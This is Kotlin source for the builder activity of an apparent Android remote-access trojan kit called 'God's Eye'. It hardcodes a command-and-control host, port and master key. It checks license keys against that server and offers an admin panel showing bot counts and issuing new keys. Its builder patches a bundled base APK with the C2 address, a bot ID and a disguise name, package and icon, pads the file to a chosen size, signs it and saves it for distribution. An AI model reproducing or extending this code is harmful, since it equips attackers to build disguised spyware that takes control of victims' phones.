package com.godseye.generator

import android.app.Activity
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.BitmapDrawable
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.Settings
import android.text.InputType
import android.view.Gravity
import android.view.ViewGroup
import android.widget.*
import org.json.JSONObject
import java.io.File
import java.io.FileOutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.util.zip.ZipEntry
import java.util.zip.ZipInputStream
import java.util.zip.ZipOutputStream

class BuilderActivity : Activity() {

    private val C2_HOST    = "godseye.spcfy.eu"
    private val C2_PORT    = 26720
    private val MASTER_KEY = "GODSEYE-ADMIN-2026"

    private lateinit var botF:      EditText
    private lateinit var nameF:     EditText
    private lateinit var pkgF:      EditText
    private lateinit var sizeF:     EditText
    private lateinit var iconBtn:   Button
    private lateinit var iconLabel: TextView
    private lateinit var status:    TextView
    private var iconFile: File? = null
    private val PICK_ICON = 0xE1

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        // Try to grab the app's own icon as default
        try {
            val icon = packageManager.getApplicationIcon(packageName)
            if (icon is BitmapDrawable) {
                val f = File(cacheDir, "default_icon.png")
                FileOutputStream(f).use { icon.bitmap.compress(Bitmap.CompressFormat.PNG, 100, it) }
                iconFile = f
            }
        } catch (_: Throwable) {}

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R &&
            !Environment.isExternalStorageManager()) {
            showPermissionScreen(); return
        }
        showActivationScreen()
    }

    // ── Helpers ───────────────────────────────────────────────────────────

    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()

    private fun bgGradient() = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE; cornerRadius = dp(12).toFloat()
        setColor(Color.parseColor("#0a0e07")); setStroke(dp(1), Color.parseColor("#1c3a1c"))
    }
    private fun bgButton() = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE; cornerRadius = dp(8).toFloat()
        setColor(Color.parseColor("#00ff41"))
    }
    private fun bgOutline() = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE; cornerRadius = dp(8).toFloat()
        setColor(Color.TRANSPARENT); setStroke(dp(1), Color.parseColor("#00ff41"))
    }
    private fun styleInput(et: EditText) {
        et.typeface = Typeface.MONOSPACE
        et.setTextColor(Color.parseColor("#00ff41"))
        et.setHintTextColor(Color.parseColor("#2a5a2a"))
        et.setBackgroundColor(Color.parseColor("#101810"))
        et.setPadding(dp(16), dp(16), dp(16), dp(16))
        et.textSize = 14f
    }

    // ── Permission screen ─────────────────────────────────────────────────

    private fun showPermissionScreen() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgGradient()
            setPadding(dp(25), dp(25), dp(25), dp(25))
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.addRule(RelativeLayout.CENTER_IN_PARENT); it.setMargins(dp(20),0,dp(20),0) }
        }
        card.addView(TextView(this).apply {
            text = "PERMISSION REQUIRED"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#ff0041")); textSize = 18f
            gravity = Gravity.CENTER; setPadding(0,0,0,dp(20))
        })
        card.addView(TextView(this).apply {
            text = "God's Eye needs 'All files access' to save generated APKs to Downloads."
            typeface = Typeface.MONOSPACE; setTextColor(Color.parseColor("#7aff9a"))
            textSize = 12f; gravity = Gravity.CENTER; setPadding(0,0,0,dp(20))
        })
        val btn = Button(this).apply {
            text = "GRANT PERMISSION"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bgButton()
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(50))
        }
        card.addView(btn); root.addView(card); setContentView(root)
        btn.setOnClickListener {
            startActivity(Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
                .apply { data = Uri.parse("package:$packageName") })
            finish()
        }
    }

    // ── Activation / key gate ─────────────────────────────────────────────

    private fun showActivationScreen() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgGradient()
            setPadding(dp(30), dp(40), dp(30), dp(40)); gravity = Gravity.CENTER_HORIZONTAL
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.addRule(RelativeLayout.CENTER_IN_PARENT); it.setMargins(dp(30),0,dp(30),0) }
        }
        card.addView(TextView(this).apply {
            text = "GOD'S EYE"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41")); textSize = 24f
            letterSpacing = 0.2f; gravity = Gravity.CENTER; setPadding(0,0,0,dp(5))
        })
        card.addView(TextView(this).apply {
            text = "ACTIVATION REQUIRED"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a")); textSize = 12f
            gravity = Gravity.CENTER; setPadding(0,0,0,dp(30))
        })
        val keyIn = EditText(this).apply {
            hint = "Activation Key"; styleInput(this)
            inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PASSWORD
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.bottomMargin = dp(20) }
        }
        val actBtn = Button(this).apply {
            text = "ACTIVATE"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bgButton()
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(50)
            ).also { it.bottomMargin = dp(10) }
        }
        val statusTv = TextView(this).apply {
            text = ""; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#ff0041")); textSize = 12f; gravity = Gravity.CENTER
        }
        card.addView(keyIn); card.addView(actBtn); card.addView(statusTv)
        root.addView(card); setContentView(root)

        actBtn.setOnClickListener {
            val key = keyIn.text.toString().trim()
            if (key.isBlank()) { statusTv.text = "[!] key required"; return@setOnClickListener }

            // ── Master key — bypass C2, works offline ──────────────────
            if (key == MASTER_KEY) { showAdminPanel(); return@setOnClickListener }

            // ── Regular key — verify with C2 ──────────────────────────
            statusTv.setTextColor(Color.parseColor("#7aff9a")); statusTv.text = "[*] verifying..."
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/generator/verify").openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"; conn.doOutput = true
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use { it.write("""{"key":"$key"}""".toByteArray()) }
                    if (conn.responseCode == 200) {
                        val j = JSONObject(conn.inputStream.bufferedReader().readText())
                        val ok = j.optBoolean("ok", false)
                        val isAdmin = j.optBoolean("admin", false)
                        runOnUiThread {
                            when {
                                isAdmin   -> showAdminPanel()
                                ok        -> showBuilderScreen()
                                else      -> { statusTv.setTextColor(Color.parseColor("#ff0041"))
                                               statusTv.text = "[!] invalid key" }
                            }
                        }
                    } else {
                        runOnUiThread {
                            statusTv.setTextColor(Color.parseColor("#ff0041"))
                            statusTv.text = "[!] invalid key (${conn.responseCode})"
                        }
                    }
                } catch (_: Exception) {
                    // C2 unreachable — deny unless master key (already handled above)
                    runOnUiThread {
                        statusTv.setTextColor(Color.parseColor("#ff0041"))
                        statusTv.text = "[!] C2 unreachable"
                    }
                }
            }.start()
        }
    }

    // ── Admin panel ───────────────────────────────────────────────────────

    private fun showAdminPanel() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgGradient()
            setPadding(dp(25), dp(25), dp(25), dp(25))
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.addRule(RelativeLayout.CENTER_IN_PARENT); it.setMargins(dp(20),0,dp(20),0) }
        }
        card.addView(TextView(this).apply {
            text = "ADMIN CONSOLE"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#ff0041")); textSize = 18f
            letterSpacing = 0.1f; gravity = Gravity.CENTER; setPadding(0,0,0,dp(20))
        })
        val statsTv = TextView(this).apply {
            text = "Loading..."; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41")); textSize = 12f; setPadding(0,0,0,dp(20))
        }
        val genBtn = Button(this).apply {
            text = "GENERATE NEW KEY"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bgButton()
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(50)
            ).also { it.bottomMargin = dp(15) }
        }
        val resultTv = TextView(this).apply {
            text = ""; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a")); textSize = 14f
            gravity = Gravity.CENTER; setPadding(0,dp(10),0,dp(10))
        }
        val backBtn = Button(this).apply {
            text = "BACK"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41")); background = bgOutline()
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(44))
        }
        card.addView(statsTv); card.addView(genBtn); card.addView(resultTv); card.addView(backBtn)
        root.addView(card); setContentView(root)

        fun loadStats() {
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/admin/stats?master_key=$MASTER_KEY")
                        .openConnection() as HttpURLConnection
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    val j = JSONObject(conn.inputStream.bufferedReader().readText())
                    runOnUiThread {
                        statsTv.text = "Keys: ${j.optInt("active_keys")}/${j.optInt("total_keys")}  " +
                            "Bots: ${j.optInt("online_bots")}/${j.optInt("total_bots")}"
                    }
                } catch (_: Throwable) { runOnUiThread { statsTv.text = "stats unavailable" } }
            }.start()
        }
        loadStats()

        genBtn.setOnClickListener {
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/admin/generate_key")
                        .openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"; conn.doOutput = true
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use { it.write("""{"master_key":"$MASTER_KEY"}""".toByteArray()) }
                    val k = JSONObject(conn.inputStream.bufferedReader().readText()).optString("key", "")
                    runOnUiThread { resultTv.text = "NEW KEY:\n$k"; loadStats() }
                } catch (_: Throwable) { runOnUiThread { resultTv.text = "[!] failed" } }
            }.start()
        }
        backBtn.setOnClickListener { showActivationScreen() }
    }

    // ── Builder screen ────────────────────────────────────────────────────

    private fun showBuilderScreen() {
        val root   = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val scroll = ScrollView(this).apply {
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT)
        }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgGradient()
            setPadding(dp(25), dp(25), dp(25), dp(25))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT
            ).also { it.setMargins(dp(20), dp(20), dp(20), dp(20)) }
        }

        fun label(s: String) = TextView(this).apply {
            text = s; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41")); textSize = 10f
            setPadding(0, dp(15), 0, dp(4))
        }
        fun field(hint: String, def: String = "") = EditText(this).apply {
            this.hint = hint; setText(def); styleInput(this)
        }

        card.addView(TextView(this).apply {
            text = "BUILDER"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); textSize = 18f
            letterSpacing = 0.1f; setPadding(0, 0, 0, dp(15))
        })

        card.addView(label("BOT ID"))
        botF = field("Bot ID (blank = auto)")
        card.addView(botF)

        card.addView(label("APP NAME  /  PACKAGE"))
        val nameRow = LinearLayout(this).apply { orientation = LinearLayout.HORIZONTAL }
        nameF = field("App Name", "GodsEye").apply {
            layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
                .also { it.rightMargin = dp(8) }
        }
        pkgF = field("Package", "com.godseye.rat").apply {
            layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1.5f)
        }
        nameRow.addView(nameF); nameRow.addView(pkgF); card.addView(nameRow)

        card.addView(label("TARGET APK SIZE MB  (0 = no padding)"))
        sizeF = field("0", "0").apply { inputType = InputType.TYPE_CLASS_NUMBER }
        card.addView(sizeF)

        card.addView(label("APP ICON"))
        iconBtn = Button(this).apply {
            text = "◈ SELECT ICON"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); background = bgOutline()
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(44)
            ).also { it.topMargin = dp(5) }
        }
        iconLabel = TextView(this).apply {
            text = if (iconFile != null) "[+] using default icon" else "[no icon]"
            typeface = Typeface.MONOSPACE; setTextColor(Color.parseColor("#2a5a2a"))
            textSize = 10f; gravity = Gravity.CENTER; setPadding(0, dp(6), 0, 0)
        }
        card.addView(iconBtn); card.addView(iconLabel)

        val genBtn = Button(this).apply {
            text = "▶ GENERATE APK"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bgButton()
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(50)
            ).also { it.topMargin = dp(20) }
        }
        status = TextView(this).apply {
            text = "[idle]"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a")); textSize = 11f
            gravity = Gravity.CENTER; setPadding(0, dp(10), 0, 0)
        }
        card.addView(genBtn); card.addView(status)
        scroll.addView(card); root.addView(scroll); setContentView(root)

        iconBtn.setOnClickListener {
            startActivityForResult(
                Intent(Intent.ACTION_GET_CONTENT).apply { type = "image/*" }, PICK_ICON)
        }

        genBtn.setOnClickListener {
            val bot    = botF.text.toString().trim().ifBlank { "bot-${System.currentTimeMillis()}" }
            val name   = nameF.text.toString().trim().ifBlank { "GodsEye" }
            val pkg    = pkgF.text.toString().trim().ifBlank { "com.godseye.rat" }
            val sizeMb = sizeF.text.toString().toLongOrNull()?.coerceIn(0L, 499L) ?: 0L

            status.setTextColor(Color.parseColor("#7aff9a"))
            status.text = "[*] starting…"
            genBtn.isEnabled = false

            Thread {
                try {
                    // ── Identity — exact API from Identity.kt ──────────────
                    val genId   = Identity.genId(this)
                    val genTok  = Identity.genToken(this)
                    val tokHash = Identity.sha256(genTok + "pwd")

                    // Register with C2
                    register(C2_HOST, C2_PORT, genId, genTok, "pwd")

                    // ── Icon — exact API from IconForge.kt ─────────────────
                    val iconSet: Map<String, ByteArray> = iconFile?.let {
                        try { IconForge.renderSet(this, it) }
                        catch (_: Throwable) { emptyMap() }
                    } ?: emptyMap()

                    log("[1/4] Loading base.apk…")
                    val base = assets.open("base.apk").readBytes()
                    log("      ${base.size / 1024} KB")

                    // ── PatchSpec — exact fields from ApkPatcher.kt ────────
                    val spec = PatchSpec(
                        c2Host          = C2_HOST,
                        c2Port          = C2_PORT,
                        botId           = bot,
                        genId           = genId,
                        tokenHash       = tokHash,
                        appLabel        = name,
                        pkgName         = pkg,
                        scheme          = "ws",
                        iconSet         = iconSet
                    )

                    log("[2/4] Patching…")
                    val patched = ApkPatcher.patch(base, spec, cacheDir)
                    log("      ${patched.size / 1024} KB")

                    // ── Safe ZIP Padding ───────────────────────────────────
                    val unsigned = File(cacheDir, "unsigned_${System.currentTimeMillis()}.apk")
                    
                    if (sizeMb > 0) {
                        val targetBytes = sizeMb * 1024L * 1024L
                        val currentBytes = patched.size.toLong()
                        val paddingNeeded = targetBytes - currentBytes

                        if (paddingNeeded > 0) {
                            log("      Padding ZIP: +${paddingNeeded / 1024 / 1024} MB")
                            
                            // Rewrite ZIP with a dummy padding file
                            ZipInputStream(patched.inputStream()).use { zin ->
                                ZipOutputStream(FileOutputStream(unsigned)).use { zout ->
                                    
                                    // 1. Copy original files
                                    var entry = zin.nextEntry
                                    while (entry != null) {
                                        zout.putNextEntry(ZipEntry(entry.name))
                                        zin.copyTo(zout)
                                        zout.closeEntry()
                                        entry = zin.nextEntry
                                    }

                                    // 2. Add dummy padding file in 1MB chunks
                                    zout.putNextEntry(ZipEntry("assets/padding.dat"))
                                    val chunk = ByteArray(1024 * 1024)
                                    var remaining = paddingNeeded
                                    while (remaining > 0) {
                                        val toWrite = minOf(remaining, chunk.size.toLong()).toInt()
                                        zout.write(chunk, 0, toWrite)
                                        remaining -= toWrite
                                    }
                                    zout.closeEntry()
                                }
                            }
                        } else {
                            // Target size is smaller than patched APK, save original
                            FileOutputStream(unsigned).use { it.write(patched) }
                        }
                    } else {
                        FileOutputStream(unsigned).use { it.write(patched) }
                    }

                    log("[3/4] Signing…")
                    val signed = File(cacheDir, "signed_${System.currentTimeMillis()}.apk")
                    val ok = try { Signer.sign(this, unsigned, signed) } catch (_: Throwable) { false }

                    val finalApk = if (ok && signed.exists() && signed.length() > 0) {
                        log("      Signed: ${signed.length() / 1024} KB")
                        signed
                    } else {
                        log("      Sign skipped — saving unsigned")
                        unsigned
                    }

                    log("[4/4] Saving…")
                    val dl = File(
                        Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS),
                        "$name.apk"
                    )
                    // Stream copy — no full file in RAM
                    finalApk.inputStream().use { inp ->
                        FileOutputStream(dl).use { out -> inp.copyTo(out, bufferSize = 512 * 1024) }
                    }

                    // Cleanup temp files
                    try { unsigned.delete() } catch (_: Throwable) {}
                    try { if (ok) signed.delete() } catch (_: Throwable) {}

                    runOnUiThread {
                        status.setTextColor(Color.parseColor("#00ff41"))
                        status.text = "[+] DONE\n${dl.absolutePath}\n${dl.length() / 1024 / 1024} MB"
                        genBtn.isEnabled = true
                    }
                } catch (t: Throwable) {
                    runOnUiThread {
                        status.setTextColor(Color.parseColor("#ff0041"))
                        status.text = "[!] ${t.javaClass.simpleName}: ${t.message}"
                        genBtn.isEnabled = true
                    }
                }
            }.start()
        }
    }

    private fun log(msg: String) = runOnUiThread {
        status.append("\n$msg")
    }

    override fun onActivityResult(req: Int, res: Int, data: Intent?) {
        super.onActivityResult(req, res, data)
        if (req == PICK_ICON && res == RESULT_OK) {
            data?.data?.let { uri ->
                try {
                    val f = File(cacheDir, "icon_pick.png")
                    contentResolver.openInputStream(uri)?.use { i ->
                        FileOutputStream(f).use { o -> i.copyTo(o) }
                    }
                    iconFile = f
                    iconLabel.text = "[+] icon loaded: ${f.length() / 1024} KB"
                } catch (t: Throwable) { iconLabel.text = "[!] icon fail: ${t.message}" }
            }
        }
    }

    private fun register(host: String, port: Int, genId: String, token: String, pwd: String) {
        try {
            val conn = URL("http://$C2_HOST:$C2_PORT/api/generator/register")
                .openConnection() as HttpURLConnection
            conn.requestMethod = "POST"; conn.doOutput = true
            conn.connectTimeout = 8_000; conn.readTimeout = 8_000
            conn.setRequestProperty("content-type", "application/json")
            conn.outputStream.use {
                it.write("""{"gen_id":"$genId","token":"$token","pwd":"$pwd"}""".toByteArray())
            }
            conn.responseCode
        } catch (_: Throwable) {}
    }
}